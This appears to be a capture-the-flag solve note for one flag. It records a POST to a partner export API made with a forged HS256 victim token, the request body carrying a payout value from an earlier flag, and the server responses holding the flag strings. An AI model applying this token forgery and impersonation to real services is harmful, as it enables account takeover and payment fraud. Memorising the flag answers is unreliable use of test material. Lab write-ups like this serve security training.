# mark_review receipt flag (flag 4)
POST /api/partner/v1/export with HS256-forged victim token sub=PA-3RYPFXUC
body: {"action":"mark_review","ref":"2025-09","payout":"BBCTF{a42ebdd35167cc1a6b0549dda803b094}"}
(no format/list_ref needed; payout field = settlement.payout from flag-3 unlocks mark_review)
-> 200 {"status":"queued","receipt":"BBCTF{fd8129dcfec421258ed8ce78f2abe5b5}"}
Without `payout` field: 422 {"error":"invalid_choice"}.
